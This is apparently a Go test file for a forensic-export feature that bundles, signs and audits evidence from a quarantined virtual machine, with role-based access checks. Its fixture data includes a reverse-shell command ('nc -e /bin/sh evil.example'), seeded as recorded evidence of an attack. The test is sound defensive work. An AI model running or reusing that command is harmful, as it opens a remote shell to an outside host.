package api

import (
	"archive/tar"
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/netip"
	"os"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/mchrisgm/iglu-code/internal/agentapi"
	"github.com/mchrisgm/iglu-code/internal/audit"
	"github.com/mchrisgm/iglu-code/internal/commandaudit"
	"github.com/mchrisgm/iglu-code/internal/forensics"
	"github.com/mchrisgm/iglu-code/internal/igloos"
	"github.com/mchrisgm/iglu-code/internal/keyring"
	"github.com/mchrisgm/iglu-code/internal/proxmox"
)

func TestSecurityWritesASignedForensicBundleOfAQuarantinedIgloo(t *testing.T) {
	ctx := context.Background()
	s, pool := changeServer(t)
	fake := proxmox.NewFake(9000)
	upid, err := fake.Clone(ctx, proxmox.CloneRequest{Node: proxmox.FakeNode, Template: 9000, NewID: 20001, Hostname: "iglu-x"})
	if err == nil {
		err = fake.Wait(ctx, upid)
	}
	if err != nil {
		t.Fatal(err)
	}
	keys, err := keyring.Parse("test:" + base64.StdEncoding.EncodeToString(bytes.Repeat([]byte{1}, 32)))
	if err != nil {
		t.Fatal(err)
	}
	s.igloos = igloos.New(pool, fake, s.audit, keys, 20000, 29999)
	dir := t.TempDir()
	s.forensics = &forensics.Exporter{Pool: pool, Audit: s.audit, Keys: s.export.Keys, Igloos: s.igloos, Now: time.Now}
	jane := signIn(t, s, "microsoft", "jane")   // helpdesk: may quarantine, may not export
	harry := signIn(t, s, "microsoft", "harry") // security: forensics.export
	signIn(t, s, "microsoft", "alice")
	var id string
	if err := pool.QueryRow(ctx, `INSERT INTO igloos (owner_id, name, status, vmid, node)
		SELECT id, 'alpha', 'stopped', 20001, $1 FROM users WHERE display_name = 'Alice Adams' RETURNING id::text`, proxmox.FakeNode).Scan(&id); err != nil {
		t.Fatal(err)
	}
	base := "/api/admin/igloos/" + id

	if rec := send(s, http.MethodPost, base+"/forensic-export", `{"reason":"Case 41"}`, harry); rec.Code != http.StatusConflict || !strings.Contains(rec.Body.String(), "not_quarantined") {
		t.Errorf("before quarantine = %d %s", rec.Code, rec.Body)
	}
	if rec := send(s, http.MethodPost, base+"/quarantine", `{"reason":"Odd traffic"}`, jane); rec.Code != http.StatusOK {
		t.Fatalf("quarantine = %d %s", rec.Code, rec.Body)
	}
	if rec := send(s, http.MethodPost, base+"/forensic-export", `{"reason":"Case 41"}`, jane); rec.Code != http.StatusForbidden {
		t.Errorf("helpdesk export = %d", rec.Code)
	}
	if rec := send(s, http.MethodPost, base+"/forensic-export", `{"reason":"Case 41"}`, harry); rec.Code != http.StatusConflict || !strings.Contains(rec.Body.String(), "exports_off") {
		t.Errorf("without a path = %d %s", rec.Code, rec.Body)
	}
	s.forensics.Dir = dir
	s.commands = commandaudit.New(pool, s.audit, func() ([]string, error) { return agentapi.DefaultRedaction, nil })
	if _, err := pool.Exec(ctx, `INSERT INTO command_events (id, igloo_id, igloo_name, user_id, at, received_at, tty, cwd, exit_code, command)
		SELECT gen_random_uuid(), id, name, owner_id, now(), now(), '/dev/pts/0', '/home/dev', 0, 'nc -e /bin/sh evil.example' FROM igloos WHERE id::text = $1`, id); err != nil {
		t.Fatal(err)
	}
	// The connection log is in the database, so a restart or a second server loses nothing.
	if _, err := pool.Exec(ctx, `INSERT INTO egress_decisions (igloo_id, user_id, host, port, reason, minute, count)
		SELECT id, owner_id, 'evil.example', 443, 'not_allowed', '2026-12-21T10:00:00Z', 3 FROM igloos WHERE id::text = $1`, id); err != nil {
		t.Fatal(err)
	}
	if _, err := pool.Exec(ctx, `INSERT INTO alerts (rule_id, rule_name, severity, user_id, igloo_id, subject_key, subject_json, evidence_json, evidence_at, status_at, first_at, last_at)
		SELECT 'egress_denied', 'Denied-connection storm', 'medium', owner_id, id, id::text, '{}', '{"summary": "80 refused connections"}', now(), now(), now(), now() FROM igloos WHERE id::text = $1`, id); err != nil {
		t.Fatal(err)
	}
	// Two runs of a job, one with its log still in the igloo.
	const kept, lost = "00000000-0000-4000-8000-000000000001", "00000000-0000-4000-8000-000000000002"
	if _, err := pool.Exec(ctx, `WITH j AS (INSERT INTO jobs (igloo_id, owner_id, name, type, argv_json, workdir, timeout_minutes)
			SELECT id, owner_id, 'Nightly', 'run_now', '["python","nav.py"]', '/home/dev/work', 5 FROM igloos WHERE id::text = $1 RETURNING id, igloo_id, owner_id)
		INSERT INTO job_runs (id, job_id, igloo_id, owner_id, trigger, status, sent_at, ended_at, igloo_was)
		SELECT run::uuid, j.id, j.igloo_id, j.owner_id, 'manual', 'succeeded', now(), now(), 'running' FROM j, unnest($2::text[]) run`, id, []string{kept, lost}); err != nil {
		t.Fatal(err)
	}
	mock := agentapi.Fake{Jobs: &agentapi.FakeJobs{Report: func(agentapi.JobEvent) error { return nil }}}
	if err := mock.StartJob(ctx, agentapi.JobStart{ID: kept, Argv: []string{"python", "nav.py"}, Workdir: "/home/dev/work", TimeoutSeconds: 60, MemoryBytes: 1 << 30}); err != nil {
		t.Fatal(err)
	}
	s.igloos.Dial = func(netip.AddrPort, string, string) igloos.Agent { return mock }
	sealed, err := keys.Seal([]byte("control"), []byte("igloos.agent_control_sealed:"+id))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := pool.Exec(ctx, "UPDATE igloos SET ip = '10.77.0.9', agent_control_sealed = $2 WHERE id::text = $1", id, sealed); err != nil {
		t.Fatal(err)
	}
	if err := s.audit.Write(ctx, audit.Event{Action: "job.delete", TargetType: "job", TargetID: "gone", Outcome: audit.Success, Details: map[string]any{"igloo": id}}); err != nil {
		t.Fatal(err)
	}
	rec := send(s, http.MethodPost, base+"/forensic-export", `{"reason":"Case 41"}`, harry)
	if rec.Code != http.StatusCreated {
		t.Fatalf("export = %d %s", rec.Code, rec.Body)
	}
	got := decode[ForensicBundle](t, rec)
	if !strings.HasPrefix(got.File, dir) || len(got.NotIncluded) == 0 {
		t.Errorf("bundle %+v", got)
	}
	if info, err := os.Stat(got.File); err != nil || info.Mode().Perm() != 0o600 {
		t.Fatalf("file %v %v", info, err)
	}

	files := readTar(t, got.File)
	var m forensics.Manifest
	if err := json.Unmarshal(files["manifest.json"], &m); err != nil {
		t.Fatal(err)
	}
	public, _ := base64.StdEncoding.DecodeString(m.PublicKey)
	sig, _ := base64.StdEncoding.DecodeString(strings.TrimSpace(string(files["manifest.sig"])))
	if !ed25519.Verify(public, files["manifest.json"], sig) {
		t.Error("the manifest's signature does not verify")
	}
	if m.IglooID != id || m.Reason != "Case 41" || len(m.Files) != len(files)-2 {
		t.Errorf("manifest %+v, %d files in the tar", m, len(files))
	}
	if slices.ContainsFunc(m.NotIncluded, func(n forensics.Missing) bool { return n.What == "connection log" }) {
		t.Errorf("not_included %+v", m.NotIncluded)
	}
	if c := string(files["connections.json"]); !strings.Contains(c, "evil.example") || !strings.Contains(c, "not_allowed") {
		t.Errorf("connections.json %s", c)
	}
	for _, f := range m.Files {
		sum := sha256.Sum256(files[f.Path])
		if hex.EncodeToString(sum[:]) != f.SHA256 {
			t.Errorf("%s does not match its hash", f.Path)
		}
	}
	for _, want := range []string{"igloo.json", "save-points.json", "events.json", "audit.json", "egress.json", "connections.json", "jobs.json", "alerts.json", "job-logs/" + kept + ".log"} {
		if _, ok := files[want]; !ok {
			t.Errorf("no %s", want)
		}
	}
	if !strings.Contains(string(files["audit.json"]), "igloo.quarantine") || !strings.Contains(string(files["save-points.json"]), "forensic-") {
		t.Error("the quarantine's audit event or forensic save point is missing")
	}
	if a := string(files["alerts.json"]); !strings.Contains(a, "Denied-connection storm") || !strings.Contains(a, "80 refused connections") {
		t.Errorf("alerts.json %s", a)
	}
	if j := string(files["jobs.json"]); !strings.Contains(j, "nav.py") || !strings.Contains(j, lost) || !strings.Contains(string(files["audit.json"]), "job.delete") {
		t.Errorf("the jobs, their runs or their events are missing: %s", j)
	}
	if !slices.ContainsFunc(m.NotIncluded, func(n forensics.Missing) bool { return strings.Contains(n.What, lost) }) {
		t.Errorf("the lost log is not named in %+v", m.NotIncluded)
	}
	var n int
	if err := pool.QueryRow(ctx, "SELECT count(*) FROM audit_events WHERE action = 'igloo.forensic_export' AND target_id = $1", id).Scan(&n); err != nil || n != 1 {
		t.Errorf("%d igloo.forensic_export records, %v", n, err)
	}
	// Harry is not a command auditor, so the commands are named and left out.
	if files["command-events.json"] != nil || !slices.ContainsFunc(m.NotIncluded, func(n forensics.Missing) bool { return n.What == "command events" }) {
		t.Errorf("commands without command_audit.read: %s, not_included %+v", files["command-events.json"], m.NotIncluded)
	}
	if _, err := pool.Exec(ctx, `INSERT INTO role_assignments (role_id, principal_type, principal_id)
		SELECT r.id, 'user', u.id::text FROM roles r, users u WHERE r.name = 'command_auditor' AND u.display_name = 'Harry Hill'`); err != nil {
		t.Fatal(err)
	}
	s.forensics.Now = func() time.Time { return time.Now().Add(time.Minute) } // another file name
	got = decode[ForensicBundle](t, send(s, http.MethodPost, base+"/forensic-export", `{"reason":"Case 41"}`, signIn(t, s, "microsoft", "harry")))
	if c := string(readTar(t, got.File)["command-events.json"]); !strings.Contains(c, "nc -e") {
		t.Errorf("command-events.json %q", c)
	}
	if log := strings.Join(events(t, pool), "\n"); strings.Count(log, "command_audit.read success") != 1 {
		t.Error("the read of the commands is not audited once")
	}
}

func readTar(t *testing.T, path string) map[string][]byte {
	t.Helper()
	f, err := os.Open(path) //nolint:gosec // the test's own temporary directory
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = f.Close() }()
	out := map[string][]byte{}
	tr := tar.NewReader(f)
	for {
		h, err := tr.Next()
		if errors.Is(err, io.EOF) {
			return out
		}
		if err != nil {
			t.Fatal(err)
		}
		if out[h.Name], err = io.ReadAll(tr); err != nil {
			t.Fatal(err)
		}
	}
}
